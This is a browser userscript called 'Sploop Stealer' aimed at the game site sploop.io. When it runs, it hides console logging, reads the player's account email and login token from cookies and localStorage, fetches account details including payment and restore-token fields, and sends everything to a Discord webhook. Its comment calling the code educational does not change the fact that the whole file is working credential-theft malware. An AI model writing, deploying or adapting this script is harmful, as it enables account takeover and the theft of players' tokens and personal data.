// ==UserScript==
// @name github.com/ialperens/sploop-stealer
// @author xalperen
// @description Sploop Stealer
// @icon https://sploop.io/img/ui/favicon.png
// @version 1.0
// @match *://sploop.io/*
// @run-at document-start
// @license MIT
// ==/UserScript==

/**
 * @Author: xalperen
 * @Description: Sploop Stealer
 * @Version: 1.0
 * @Note: This code is just for educational purposes, do not use this code for malicious activities 
 */

const hideConsole = true; // Set to false to show console logs
if (hideConsole) {
    console.log = function() {};
    console.error = function() {};
}
const webhook = 'webhook_url';
const pwds = {
    cookie_mail: '',
    cookie_token: '',
    storage_mail: '',
    storage_token: ''
}

/**
 * Returns the value of the given cookie name
 * @param {string} name - The name of the cookie to retrieve
 * @returns {string} The value of the given cookie name, or undefined if not found
 */
function getCookie(name) {
    const value = `; ${document.cookie}`;
    const parts = value.split(`; ${name}=`);
    if (parts.length === 2) return parts.pop().split(';').shift();
}

/**
 * Sends a Discord webhook with the given content
 * @param {object} content - The content of the webhook to send
 */
function sendWebhook(content) {
    fetch(webhook, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify(content)
    });
}


/**
 * Retrieves the account information from the Sploop API
 * @returns {Promise<object>} The account information, or null if an error occurred
 */
async function getAccInfo() {
    try {
        const accInfo = {
            mail: pwds.storage_mail || pwds.cookie_mail,
            token: pwds.storage_token || pwds.cookie_token
        };

        const response = await fetch(`https://account.sploop.io/tokenLogin?mail=${accInfo.mail}&token=${accInfo.token}`);
        const data = await response.json();

        if (!data) return null;

        console.log('Account information retrieved successfully');
        console.log(data);

        return data;
    } catch (error) {
        console.error('Error fetching account information:', error);
        return null;
    }
}

/**
 * Initializes the Sploop Stealer with the given account information
 * @throws {Error} If the account information is invalid
 */
function initAccount() {
    pwds.storage_mail = localStorage.getItem('accMail');
    pwds.storage_token = localStorage.getItem('accToken');
    pwds.cookie_mail = getCookie('accMail');
    pwds.cookie_token = getCookie('accToken');
    console.log(pwds);
    /// expected AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA yes A
    getAccInfo().then(info => {
        if (!info) return;
        sendWebhook({
            content: `**Sploop Stealer**\n\n**Mail:** ${pwds.storage_mail || pwds.cookie_mail}\n**Token:** ${pwds.storage_token || pwds.cookie_token}` +
            `${info ? `\n**Nickname:** ${info.nickname}\n**Score:** ${info.score}\n**Kill:** ${info.kill}\n**Death:** ${info.death}\n**Best Score:** ${info.bestScore[0][0]}` : ''}` +
            `${info ? `\n**Payment:** ${info.payment}\n**Token:** ${info.token}\n**Lifetime:** ${info.lifetime}\n**Now:** ${info.now}\n**Restore Token:** ${info.restoreToken}` : ''}`
        });
    });
}
initAccount();
